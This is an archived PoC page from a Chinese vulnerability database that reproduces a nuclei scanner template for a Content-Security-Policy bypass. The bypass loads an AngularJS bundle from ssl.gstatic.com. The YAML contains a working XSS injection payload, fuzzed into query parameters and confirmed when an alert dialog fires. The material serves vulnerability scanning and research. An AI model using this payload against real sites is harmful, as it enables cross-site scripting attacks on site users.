---
title: 'gstatic-ssl-csp-bypass: Content-Security-Policy Bypass - GStatic SSL'
cve: ''
severity: 中危
type: ''
vendor: ''
product: gstatic
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/gstatic-ssl-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/GNg8-xTqyexY6yyPgmVddFaH-SRCPBy4tqB32E0pQ_DVzyOlbDjF5L-PFw9w2hhShllsQe_NTRHO9jpkTmZM2aO3_8_wuPoj6PAQRrtJ_eqHdK5mhMg
references:
- https://www.linkedin.com/posts/robbe-van-roey_csp-bypass-for-wwwgstaticcom-%F0%9D%9A%9C-activity-7307684957022224385-3SAm
- https://stackoverflow.com/questions/31149395/content-security-policy-error-https-ssl-gstatic-com
- https://stackoverflow.com/questions/79740220/chrome-extension-manifest-v3-insecure-csp-value-for-gstatic-com-in-ubuntu-vm
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
---

# gstatic-ssl-csp-bypass: Content-Security-Policy Bypass - GStatic SSL

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GNg8-xTqyexY6yyPgmVddFaH-SRCPBy4tqB32E0pQ_DVzyOlbDjF5L-PFw9w2hhShllsQe_NTRHO9jpkTmZM2aO3_8_wuPoj6PAQRrtJ_eqHdK5mhMg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：gstatic
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: gstatic-ssl-csp-bypass

info:
  name: Content-Security-Policy Bypass - GStatic SSL
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,gstatic-ssl,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "gstatic.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: gstatic_ssl_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - <body ng-app ng-csp><script src="//ssl.gstatic.com/fsn/angular_js-bundle1.js"></script><input autofocus ng-focus="$event.composedPath()|orderBy:\'[].constructor.from([1],alert)\'"></body>

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "gstatic_ssl_csp_xss == true"
# digest: 4b0a00483046022100edf579b2dfeab835f5a74022f5fddb19fee927cffbd3c2f37fff3a1a4d12c9f9022100953c06e125fff02d140a3c0314a99e74542e465b52585cd3ee25e3b63f3d90dd:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_gstatic-ssl-csp-bypass-content-security-policy-bypass-gstatic-ssl.yaml`](../../pocs/2025/2025_gstatic-ssl-csp-bypass-content-security-policy-bypass-gstatic-ssl.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/gstatic-ssl-csp-bypass.yaml
- https://www.linkedin.com/posts/robbe-van-roey_csp-bypass-for-wwwgstaticcom-%F0%9D%9A%9C-activity-7307684957022224385-3SAm
- https://stackoverflow.com/questions/31149395/content-security-policy-error-https-ssl-gstatic-com
- https://stackoverflow.com/questions/79740220/chrome-extension-manifest-v3-insecure-csp-value-for-gstatic-com-in-ubuntu-vm
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
